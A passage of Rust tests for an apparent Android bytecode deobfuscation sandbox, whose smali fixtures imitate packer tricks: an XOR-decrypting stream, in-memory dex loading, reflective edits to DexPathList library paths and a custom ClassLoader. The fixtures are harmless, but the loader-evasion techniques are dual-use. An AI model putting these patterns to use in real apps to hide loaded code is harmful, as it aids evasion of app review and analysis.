            facts: &facts,
            opts: &opts,
            lift: &lift,
        });
        let pure_res = ev.call(
            &RootCall {
                site: mid2,
                kind: InvokeKind::Static,
                method: mid2,
                args: Vec::new(),
            },
            &mut Fuel::new(100_000),
        );
        assert!(
            pure_res.result.is_err(),
            "PureFold must keep refusing unseeded Random / DeviceRange, got {:?}",
            pure_res.result
        );

        // 3. Superclass-aware mocking: mocking InputStream.available() intercepts DataInputStream.available()
        let mid3 = find_method(p, "Ltest/WiseFixes;", "testSuperclassMock", "()I");
        let mut req3 = base_req(mid3, Vec::new());
        req3.mocks.push(EvalMock {
            member: MemberRef::new("Ljava/io/InputStream;", "available", "()I"),
            return_value: WireValue::Int(777),
        });
        let rep3 = eval_sandbox(p, &lift, None, None, &req3);
        assert_eq!(rep3.status, EvalStatus::Returned, "{rep3:?}");
        assert_eq!(rep3.value, Some(WireValue::Int(777)));

        // 3b. Exact subclass mock beats superclass mock
        req3.mocks.push(EvalMock {
            member: MemberRef::new("Ljava/io/DataInputStream;", "available", "()I"),
            return_value: WireValue::Int(999),
        });
        let rep3b = eval_sandbox(p, &lift, None, None, &req3);
        assert_eq!(rep3b.status, EvalStatus::Returned, "{rep3b:?}");
        assert_eq!(rep3b.value, Some(WireValue::Int(999)));

        // 4. Static call must NOT falsely match a mock targeting param 0's runtime type
        let mid4 = find_method(
            p,
            "Ltest/WiseFixes;",
            "testStaticArgNotReceiver",
            "(Ljava/lang/String;)I",
        );
        let mut req4 = base_req(mid4, vec![WireValue::string("abc")]);
        req4.mocks.push(EvalMock {
            member: MemberRef::new(
                "Ljava/lang/CharSequence;",
                "testStaticArgNotReceiver",
                "(Ljava/lang/String;)I",
            ),
            return_value: WireValue::Int(666),
        });
        let rep4 = eval_sandbox(p, &lift, None, None, &req4);
        assert_eq!(rep4.status, EvalStatus::Returned, "{rep4:?}");
        assert_eq!(rep4.value, Some(WireValue::Int(3)));

        // 5. Multi-dimensional Array.newInstance bomb fails fast with Size refusal
        let mid5 = find_method(p, "Ltest/WiseFixes;", "testMultiDimBomb", "()V");
        let rep5 = eval_sandbox(p, &lift, None, None, &base_req(mid5, Vec::new()));
        assert_eq!(rep5.status, EvalStatus::Refused, "{rep5:?}");
        assert!(
            rep5.refusal
                .as_deref()
                .is_some_and(|r| r.contains("size") || r.contains("multi-dim")),
            "expected size refusal on [1000,1000,1000], got {:?}",
            rep5.refusal
        );
    })
    .expect("smali test ran");
}

#[test]
fn stage1_pure_fold_supports_reflect_array_data_input_stream_and_baos() {
    let smali = r#"
.class public Ltest/PureStdlib;
.super Ljava/lang/Object;

.method public static pureFoldRoundTrip()Ljava/lang/String;
    .registers 6
    const-class v0, Ljava/lang/String;
    const/4 v1, 0x2
    invoke-static {v0, v1}, Ljava/lang/reflect/Array;->newInstance(Ljava/lang/Class;I)Ljava/lang/Object;
    move-result-object v2
    const/4 v3, 0x0
    const-string v4, "ok"
    invoke-static {v2, v3, v4}, Ljava/lang/reflect/Array;->set(Ljava/lang/Object;ILjava/lang/Object;)V
    invoke-static {v2, v3}, Ljava/lang/reflect/Array;->get(Ljava/lang/Object;I)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, Ljava/lang/String;

    new-instance v0, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V
    const/16 v1, 0x00
    invoke-virtual {v0, v1}, Ljava/io/ByteArrayOutputStream;->write(I)V
    const/16 v1, 0x02
    invoke-virtual {v0, v1}, Ljava/io/ByteArrayOutputStream;->write(I)V
    const/16 v1, 0x76
    invoke-virtual {v0, v1}, Ljava/io/ByteArrayOutputStream;->write(I)V
    const/16 v1, 0x6d
    invoke-virtual {v0, v1}, Ljava/io/ByteArrayOutputStream;->write(I)V
    invoke-virtual {v0}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B
    move-result-object v1

    new-instance v2, Ljava/io/ByteArrayInputStream;
    invoke-direct {v2, v1}, Ljava/io/ByteArrayInputStream;-><init>([B)V
    new-instance v3, Ljava/io/BufferedInputStream;
    invoke-direct {v3, v2}, Ljava/io/BufferedInputStream;-><init>(Ljava/io/InputStream;)V
    new-instance v5, Ljava/io/DataInputStream;
    invoke-direct {v5, v3}, Ljava/io/DataInputStream;-><init>(Ljava/io/InputStream;)V
    invoke-virtual {v5}, Ljava/io/DataInputStream;->readUTF()Ljava/lang/String;
    move-result-object v5

    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, ":"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

    with_smali(&[("PureStdlib.smali", smali)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions {
            min_sdk: 21,
            ..DeobfOptions::default()
        };
        let mut ev = Evaluator::new(EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        });
        let mid = find_method(
            p,
            "Ltest/PureStdlib;",
            "pureFoldRoundTrip",
            "()Ljava/lang/String;",
        );
        let out = ev.call(
            &RootCall {
                site: mid,
                kind: InvokeKind::Static,
                method: mid,
                args: Vec::new(),
            },
            &mut Fuel::new(200_000),
        );
        assert!(
            matches!(
                &out.result,
                Ok(Returned::Value { value, .. }) if *value == WireValue::string("ok:vm")
            ),
            "PureFold must fold pure Array.newInstance + BAOS + BIS + DIS.readUTF, got {:?}",
            out.result
        );
    })
    .expect("smali test ran");
}

#[test]
fn program_filter_stream_feeds_pure_rust_zip_input_stream_and_direct_byte_buffer() {
    // A FaceTec-style decrypting `FilterInputStream` subclass wraps an XOR(0x5a)-encrypted
    // single-entry ZIP stream ("a.txt" = "hi"), drained into a pure-Rust `ZipInputStream`,
    // then the entry is copied into a direct `ByteBuffer` as `InMemoryDexClassLoader` callers do.
    let smali = r"
.class public Ltest/XorStream;
.super Ljava/io/FilterInputStream;

.method public constructor <init>(Ljava/io/InputStream;)V
    .registers 2
    invoke-direct {p0, p1}, Ljava/io/FilterInputStream;-><init>(Ljava/io/InputStream;)V
    return-void
.end method

.method public read()I
    .registers 2
    iget-object v0, p0, Ljava/io/FilterInputStream;->in:Ljava/io/InputStream;
    invoke-virtual {v0}, Ljava/io/InputStream;->read()I
    move-result v0
    if-ltz v0, :eof
    xor-int/lit8 v0, v0, 0x5a
    :eof
    return v0
.end method

.method public read([BII)I
    .registers 7
    const/4 v0, 0x0
    :loop
    if-ge v0, p3, :done
    invoke-virtual {p0}, Ltest/XorStream;->read()I
    move-result v1
    if-gez v1, :store
    if-nez v0, :done
    return v1
    :store
    int-to-byte v1, v1
    add-int v2, p2, v0
    aput-byte v1, p1, v2
    add-int/lit8 v0, v0, 0x1
    goto :loop
    :done
    return v0
.end method
";
    let main = r#"
.class public Ltest/ZipBuf;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 10
    const/16 v0, 0x25
    new-array v1, v0, [B
    fill-array-data v1, :payload
    new-instance v2, Ljava/io/ByteArrayInputStream;
    invoke-direct {v2, v1}, Ljava/io/ByteArrayInputStream;-><init>([B)V
    new-instance v3, Ltest/XorStream;
    invoke-direct {v3, v2}, Ltest/XorStream;-><init>(Ljava/io/InputStream;)V
    new-instance v4, Ljava/util/zip/ZipInputStream;
    invoke-direct {v4, v3}, Ljava/util/zip/ZipInputStream;-><init>(Ljava/io/InputStream;)V
    invoke-virtual {v4}, Ljava/util/zip/ZipInputStream;->getNextEntry()Ljava/util/zip/ZipEntry;
    move-result-object v5
    invoke-virtual {v5}, Ljava/util/zip/ZipEntry;->getName()Ljava/lang/String;
    move-result-object v5

    const/4 v0, 0x2
    new-array v6, v0, [B
    invoke-virtual {v4, v6}, Ljava/util/zip/ZipInputStream;->read([B)I
    move-result v7

    const/4 v0, 0x4
    invoke-static {v0}, Ljava/nio/ByteBuffer;->allocateDirect(I)Ljava/nio/ByteBuffer;
    move-result-object v8
    const/4 v0, 0x0
    invoke-virtual {v8, v6, v0, v7}, Ljava/nio/ByteBuffer;->put([BII)Ljava/nio/ByteBuffer;
    invoke-virtual {v8}, Ljava/nio/ByteBuffer;->flip()Ljava/nio/Buffer;
    invoke-virtual {v8}, Ljava/nio/ByteBuffer;->get()B
    move-result v9
    invoke-virtual {v8}, Ljava/nio/ByteBuffer;->remaining()I
    move-result v7

    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, ":"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0

    :payload
    .array-data 1
        0x0at 0x11t 0x59t 0x5et 0x4et 0x5at 0x5at 0x5at 0x5at 0x5at 0x5at 0x5at
        0x5at 0x5at -0x0at 0x70t -0x37t -0x7et 0x58t 0x5at 0x5at 0x5at 0x58t 0x5at
        0x5at 0x5at 0x5ft 0x5at 0x5at 0x5at 0x3bt 0x74t 0x2et 0x22t 0x2et 0x32t
        0x33t
    .end array-data
.end method
"#;
    with_smali(&[("XorStream.smali", smali), ("ZipBuf.smali", main)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(p, "Ltest/ZipBuf;", "run", "()Ljava/lang/String;");
        let rep = eval_sandbox(p, &lift, None, None, &base_req(mid, Vec::new()));
        assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
        // 'h' = 104, one byte left after get().
        assert_eq!(rep.value, Some(WireValue::string("a.txt:104:1")));
    })
    .expect("smali test ran");
}

#[test]
fn dex_path_list_native_library_directories_are_mutable_and_load_class_accepts_slashes() {
    let smali = r"
.class public Ltest/NativeDirs;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 9
    const-class v0, Ltest/NativeDirs;
    invoke-virtual {v0}, Ljava/lang/Class;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v1

    const-class v2, Ldalvik/system/BaseDexClassLoader;
    const-string v3, 'pathList'
    invoke-virtual {v2, v3}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v3
    const/4 v4, 0x1
    invoke-virtual {v3, v4}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v3, v1}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v3

    const-class v2, Ldalvik/system/DexPathList;
    const-string v5, 'nativeLibraryDirectories'
    invoke-virtual {v2, v5}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v5
    invoke-virtual {v5, v4}, Ljava/lang/reflect/Field;->setAccessible(Z)V
    invoke-virtual {v5, v3}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v6
    check-cast v6, Ljava/util/List;

    new-instance v7, Ljava/io/File;
    const-string v8, '/data/user/0/x/app_lib'
    invoke-direct {v7, v8}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    const/4 v8, 0x0
    invoke-interface {v6, v8, v7}, Ljava/util/List;->add(ILjava/lang/Object;)V
    invoke-virtual {v5, v3, v6}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V

    # Read back through a fresh Field.get: the mutation is visible.
    invoke-virtual {v5, v3}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v6
    check-cast v6, Ljava/util/List;
    invoke-interface {v6}, Ljava/util/List;->size()I
    move-result v7
    invoke-interface {v6, v8}, Ljava/util/List;->get(I)Ljava/lang/Object;
    move-result-object v8
    check-cast v8, Ljava/io/File;
    invoke-virtual {v8}, Ljava/io/File;->getPath()Ljava/lang/String;
    move-result-object v8

    # ART loadClass maps '/' to '.'.
    const-string v2, 'test/NativeDirs'
    invoke-virtual {v1, v2}, Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v2

    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v1, ':'
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"
    .replace('\'', "\"");
    with_smali(&[("NativeDirs.smali", &smali)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(p, "Ltest/NativeDirs;", "run", "()Ljava/lang/String;");
        let rep = eval_sandbox(p, &lift, None, None, &base_req(mid, Vec::new()));
        assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            rep.value,
            Some(WireValue::string(
                "2:/data/user/0/x/app_lib:test.NativeDirs"
            ))
        );
    })
    .expect("smali test ran");
}

#[test]
fn packer_loader_reflection_and_runtime_surface() {
    let smali = r"
.class public Ltest/MyLoader;
.super Ljava/lang/ClassLoader;

.method public constructor <init>(Ljava/lang/ClassLoader;)V
    .registers 2
    invoke-direct {p0, p1}, Ljava/lang/ClassLoader;-><init>(Ljava/lang/ClassLoader;)V
    return-void
.end method

.method protected loadClass(Ljava/lang/String;Z)Ljava/lang/Class;
    .registers 3
    const-class v0, Ltest/Loaded;
    return-object v0
.end method
";
    let loaded = r"
.class public Ltest/Loaded;
.super Ljava/lang/Object;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method
";
    let main = r"
.class public Ltest/Surface;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 10
    const-class v0, Ltest/Surface;
    invoke-virtual {v0}, Ljava/lang/Class;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v1

    # Program ClassLoader subclass: super(parent) + reflective virtual dispatch to its override.
    new-instance v2, Ltest/MyLoader;
    invoke-direct {v2, v1}, Ltest/MyLoader;-><init>(Ljava/lang/ClassLoader;)V
    const-class v3, Ljava/lang/ClassLoader;
    const-string v4, 'loadClass'
    const/4 v5, 0x2
    new-array v5, v5, [Ljava/lang/Class;
    const-class v6, Ljava/lang/String;
    const/4 v7, 0x0
    aput-object v6, v5, v7
    sget-object v6, Ljava/lang/Boolean;->TYPE:Ljava/lang/Class;
    const/4 v7, 0x1
    aput-object v6, v5, v7
    invoke-virtual {v3, v4, v5}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v4
    const/4 v7, 0x1
    invoke-virtual {v4, v7}, Ljava/lang/reflect/Method;->setAccessible(Z)V
    const/4 v5, 0x2
    new-array v5, v5, [Ljava/lang/Object;
    const-string v6, 'x.Y'
    const/4 v7, 0x0
    aput-object v6, v5, v7
    sget-object v6, Ljava/lang/Boolean;->FALSE:Ljava/lang/Boolean;
    const/4 v7, 0x1
    aput-object v6, v5, v7
    invoke-virtual {v4, v2, v5}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v3
    check-cast v3, Ljava/lang/Class;

    # Class.newInstance + Class.isInstance.
    invoke-virtual {v3}, Ljava/lang/Class;->newInstance()Ljava/lang/Object;
    move-result-object v4
    invoke-virtual {v3, v4}, Ljava/lang/Class;->isInstance(Ljava/lang/Object;)Z
    move-result v5

    # ClassLoader.getParent of the subclass is the app loader.
    invoke-virtual {v2}, Ljava/lang/ClassLoader;->getParent()Ljava/lang/ClassLoader;
    move-result-object v6
    if-eq v6, v1, :same
    const/4 v5, 0x0
    :same

    # findLibrary on an APK without the .so answers null.
    const-string v7, 'nope'
    invoke-virtual {v1, v7}, Ljava/lang/ClassLoader;->findLibrary(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v7
    if-eqz v7, :nolib
    const/4 v5, 0x0
    :nolib

    # Typed reflective array access with widening.
    const/4 v7, 0x4
    new-array v7, v7, [B
    const/4 v8, 0x2
    const/16 v9, -0x7
    invoke-static {v7, v8, v9}, Ljava/lang/reflect/Array;->setByte(Ljava/lang/Object;IB)V
    invoke-static {v7, v8}, Ljava/lang/reflect/Array;->getInt(Ljava/lang/Object;I)I
    move-result v8

    # System.getProperty + identityHashCode stability.
    const-string v9, 'os.arch'
    invoke-static {v9}, Ljava/lang/System;->getProperty(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v9
    invoke-static {v4}, Ljava/lang/System;->identityHashCode(Ljava/lang/Object;)I
    move-result v6
    invoke-static {v4}, Ljava/lang/System;->identityHashCode(Ljava/lang/Object;)I
    move-result v7
    if-ne v6, v7, :unstable
    if-eqz v6, :unstable
    goto :stable
    :unstable
    const/4 v5, 0x0
    :stable

    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    const-string v1, ':'
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"
    .replace('\'', "\"");
    with_smali(
        &[
            ("MyLoader.smali", smali),
            ("Loaded.smali", loaded),
            ("Surface.smali", &main),
        ],
        |p| {
            let lift = lift_fn(p);
            let mid = find_method(p, "Ltest/Surface;", "run", "()Ljava/lang/String;");
            let mut req = base_req(mid, Vec::new());
            req.trace_calls = true;
            let rep = eval_sandbox(p, &lift, None, None, &req);
            assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(rep.value, Some(WireValue::string("true:-7:aarch64")));
        },
    )
    .expect("smali test ran");
}

#[test]
fn fast_arith_scalar_loops_overflow_fuel_and_try_catch_guard() {
    let smali = r"
.class public Ltest/FastArith;
.super Ljava/lang/Object;

# Pure-scalar loop with phi swap, shifts, and packed-switch (compiled by fast_arith).
.method public static mix(I)J
    .registers 8
    # p0 = v7 (rounds)
    const-wide/16 v0, 0x1
    const-wide/16 v2, 0x3
    const/4 v4, 0x0
    :loop
    if-ge v4, v7, :done
    and-int/lit8 v5, v4, 0x3
    packed-switch v5, :pswitch_data
    :case_def
    xor-long/2addr v0, v2
    goto :step
    :case_0
    add-long/2addr v0, v2
    goto :step
    :case_1
    const/4 v6, 0x1
    shl-long v2, v2, v6
    xor-long/2addr v0, v2
    goto :step
    :case_2
    # Swap (v0, v2) to exercise simultaneous phi copy semantics.
    move-wide v5, v0
    move-wide v0, v2
    move-wide v2, v5
    :step
    add-int/lit8 v4, v4, 0x1
    goto :loop
    :done
    return-wide v0

    :pswitch_data
    .packed-switch 0x0
        :case_0
        :case_1
        :case_2
    .end packed-switch
.end method

# JLS edge cases: INT_MIN / -1 == INT_MIN, 1 << -1 == INT_MIN.
.method public static edgeCases()I
    .registers 4
    const v0, -0x80000000
    const/4 v1, -0x1
    div-int v2, v0, v1
    const/4 v3, 0x1
    shl-int v3, v3, v1
    xor-int/2addr v2, v3
    return v2
.end method

# Uncaught div-by-zero in fast_arith must throw ArithmeticException cleanly in Sandbox.
.method public static uncaughtDivZero(I)I
    .registers 3
    const/16 v0, 0x2a
    div-int v1, v0, v2
    return v1
.end method

# Same div-by-zero inside a try/catch must bypass fast_arith (!ir.meta.tries.is_empty())
# and unwind into the catch handler cleanly.
.method public static caughtDivZero(I)I
    .registers 3
    const/16 v0, 0x2a
    :try_start
    div-int v1, v0, v2
    :try_end
    return v1
    .catch Ljava/lang/ArithmeticException; {:try_start .. :try_end} :catch
    :catch
    move-exception v0
    const/16 v0, -0x3e7
    return v0
.end method
";

    // Independent Rust reference implementation of `mix(rounds)` to verify exact equivalence.
    let expected_mix = |rounds: i32| -> i64 {
        let mut v0: i64 = 1;
        let mut v2: i64 = 3;
        for i in 0..rounds {
            match i & 3 {
                0 => v0 = v0.wrapping_add(v2),
                1 => {
                    v2 = v2.wrapping_shl(1);
                    v0 ^= v2;
                }
                2 => std::mem::swap(&mut v0, &mut v2),
                _ => v0 ^= v2,
            }
        }
        v0
    };

    with_smali(&[("FastArith.smali", smali)], |p| {
        let lift = lift_fn(p);

        // 1. Scalar loop with switch & phi swap matches reference exactly.
        let mix = find_method(p, "Ltest/FastArith;", "mix", "(I)J");
        let rep = eval_sandbox(
            p,
            &lift,
            None,
            None,
            &base_req(mix, vec![WireValue::Int(64)]),
        );
        assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(rep.value, Some(WireValue::Long(expected_mix(64))));

        // 2. Fuel exhaustion refuses deterministically inside fast_arith.
        let mut tight = base_req(mix, vec![WireValue::Int(10_000)]);
        tight.max_fuel = 50;
        let tight_rep = eval_sandbox(p, &lift, None, None, &tight);
        assert_eq!(tight_rep.status, EvalStatus::Refused, "{tight_rep:?}");

        // 3. INT_MIN / -1 == INT_MIN and (1 << -1) == INT_MIN -> xor == 0.
        let edges = find_method(p, "Ltest/FastArith;", "edgeCases", "()I");
        let edge_rep = eval_sandbox(p, &lift, None, None, &base_req(edges, Vec::new()));
        assert_eq!(edge_rep.status, EvalStatus::Returned, "{edge_rep:?}");
        assert_eq!(edge_rep.value, Some(WireValue::Int(0)));

        // 4. Uncaught div-by-zero throws ArithmeticException.
        let uncaught = find_method(p, "Ltest/FastArith;", "uncaughtDivZero", "(I)I");
        let unc_rep = eval_sandbox(
            p,
            &lift,
            None,
            None,
            &base_req(uncaught, vec![WireValue::Int(0)]),
        );
        assert_eq!(unc_rep.status, EvalStatus::Threw, "{unc_rep:?}");
        assert_eq!(
            unc_rep.threw_class.as_deref(),
            Some("Ljava/lang/ArithmeticException;")
        );

        // 5. Caught div-by-zero bypasses fast_arith and returns -999.
        let caught = find_method(p, "Ltest/FastArith;", "caughtDivZero", "(I)I");
        let caught_rep = eval_sandbox(
            p,
            &lift,
            None,
            None,
            &base_req(caught, vec![WireValue::Int(0)]),
        );
        assert_eq!(caught_rep.status, EvalStatus::Returned, "{caught_rep:?}");
        assert_eq!(caught_rep.value, Some(WireValue::Int(-999)));
    })
    .expect("smali test ran");
}

#[test]
fn sandbox_session_alloc_context_wire_and_with_jni_view_service_top_level_jni() {
    let smali = r".class public Ltest/JniViewTarget;
.super Ljava/lang/Object;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static pkgOf(Landroid/content/Context;)Ljava/lang/String;
    .registers 2
    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";
    with_smali(&[("JniViewTarget.smali", smali)], |p| {
        let lift = lift_fn(p);
        let policy = SandboxPolicy {
            package_override: Some("com.example.jni".to_owned()),
            ..SandboxPolicy::default()
        };
        let mut sess = SandboxSession::new(p, &lift, None, None, policy);

        let ctx = sess
            .alloc_context_wire()
            .expect("alloc_context_wire should allocate live Context handle");
        assert!(matches!(ctx, WireValue::Object { .. }), "got {ctx:?}");

        let pkg = sess.with_jni_view(50_000, 64, &[], true, |vm| {
            assert!(vm.has_class("Ltest/JniViewTarget;"));
            assert!(!vm.has_class("Ltest/DoesNotExist;"));
            let inst = vm
                .new_object("Ltest/JniViewTarget;", "()V", &[])
                .expect("new_object should construct target");
            assert!(matches!(inst, WireValue::Object { .. }));
            // Bulk byte[] transfer (1 MiB) over JNI must fit cleanly under a 50K fuel budget.
            let big = WireValue::Array(WireArray::Byte(vec![0x42_i8; 1_024 * 1_024]));
            let wrapped = vm
                .call_method(
                    "Ljava/nio/ByteBuffer;",
                    "wrap",
                    "([B)Ljava/nio/ByteBuffer;",
                    true,
                    std::slice::from_ref(&big),
                )
                .expect("ByteBuffer.wrap of 1 MiB byte[] should succeed under 50K fuel")
                .expect("ByteBuffer.wrap should return ByteBuffer");
            assert!(matches!(wrapped, WireValue::Object { .. }));
            let loader = vm
                .new_object(
                    "Ldalvik/system/InMemoryDexClassLoader;",
                    "(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V",
                    &[wrapped, WireValue::Null("Ljava/lang/ClassLoader;".into())],
                )
                .expect("InMemoryDexClassLoader of 1 MiB ByteBuffer should succeed under 50K fuel");
            assert!(matches!(loader, WireValue::Object { .. }));
            vm.call_method(
                "Ltest/JniViewTarget;",
                "pkgOf",
                "(Landroid/content/Context;)Ljava/lang/String;",
                true,
                std::slice::from_ref(&ctx),
            )
            .expect("call_method should succeed")
        });
        assert_eq!(wire_text(pkg.as_ref().unwrap()), "com.example.jni");
    })
    .expect("smali test ran");
}

#[test]
fn jni_bridge_supports_reentrant_native_array_writeback_direct_buffer_and_exceptions() {
    struct CompleteBridge {
        java_exc_seen: std::cell::RefCell<Option<(String, String)>>,
    }

    impl JniBridgeHost for CompleteBridge {
        fn load_library(
            &self,
            _name_or_path: &str,
            _is_path: bool,
            _vm: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            Ok(())
        }

        fn call_native(
            &self,
            _call: &NativeCall,
            _vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            unreachable!("call_native_ex overrides")
        }

        fn call_native_ex(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<dexrs_vm::NativeCallResult, Refusal> {
            match call.name.as_str() {
                "nativeA" => {
                    let arg0 = call.args[0].clone();
                    // Reentrant: NativeA -> Java bounceToB -> NativeB!
                    let bounced = vm
                        .call_method(
                            "Ltest/BridgeCompleteness;",
                            "bounceToB",
                            "(I)I",
                            true,
                            &[arg0],
                        )?
                        .unwrap();
                    // Also verify Java exception capture via take_last_exception()
                    let _ = vm.call_method(
                        "Ltest/BridgeCompleteness;",
                        "throwFromJava",
                        "()V",
                        true,
                        &[],
                    );
                    *self.java_exc_seen.borrow_mut() = vm.take_last_exception();
                    // Also verify DirectByteBuffer import sentinel -> InMemoryDexClassLoader
                    let direct_wire = WireValue::Object {
                        ty: "Ljava/nio/ByteBuffer;".into(),
                        build: vec![dexrs_plugin::BuildStep {
                            member: dexrs_plugin::MemberRef::new(
                                "Ldexrs/JniRef;",
                                "directBuffer",
                                "([B)Ljava/nio/ByteBuffer;",
                            ),
                            args: vec![WireValue::Array(WireArray::Byte(
                                b"dex\n035\0direct-payload"
                                    .iter()
                                    .map(|&b| b as i8)
                                    .collect(),
                            ))],
                        }],
                    };
                    let _ = vm.new_object(
                        "Ldalvik/system/InMemoryDexClassLoader;",
                        "(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V",
                        &[
                            direct_wire,
                            WireValue::Null("Ljava/lang/ClassLoader;".into()),
                        ],
                    )?;
                    Ok(dexrs_vm::NativeCallResult {
                        value: Some(bounced),
                        ..Default::default()
                    })
                }
                "nativeB" => {
                    let n = match call.args[0] {
                        WireValue::Int(x) => x,
                        _ => 0,
                    };
                    Ok(dexrs_vm::NativeCallResult {
                        value: Some(WireValue::Int(n * 10)),
                        ..Default::default()
                    })
                }
                "mutateInPlace" => Ok(dexrs_vm::NativeCallResult {
                    value: None,
                    mutated_args: vec![(0, WireValue::Array(WireArray::Byte(vec![0x55, 0x66])))],
                    thrown_exception: None,
                }),
                "throwFromNative" => Ok(dexrs_vm::NativeCallResult {
                    value: None,
                    mutated_args: Vec::new(),
                    thrown_exception: Some((
                        "Ljava/io/IOException;".to_owned(),
                        "native-boom".to_owned(),
                    )),
                }),
                _ => Err(Refusal::new(Reason::Unmodelled, "unexpected native")),
            }
        }
    }

    let smali = r".class public Ltest/BridgeCompleteness;
.super Ljava/lang/Object;

.method public static native nativeA(I)I
.end method

.method public static native nativeB(I)I
.end method

.method public static native mutateInPlace([B)V
.end method

.method public static native throwFromNative()V
.end method

.method public static bounceToB(I)I
    .registers 2
    invoke-static {p0}, Ltest/BridgeCompleteness;->nativeB(I)I
    move-result v0
    add-int/lit8 v0, v0, 0x1
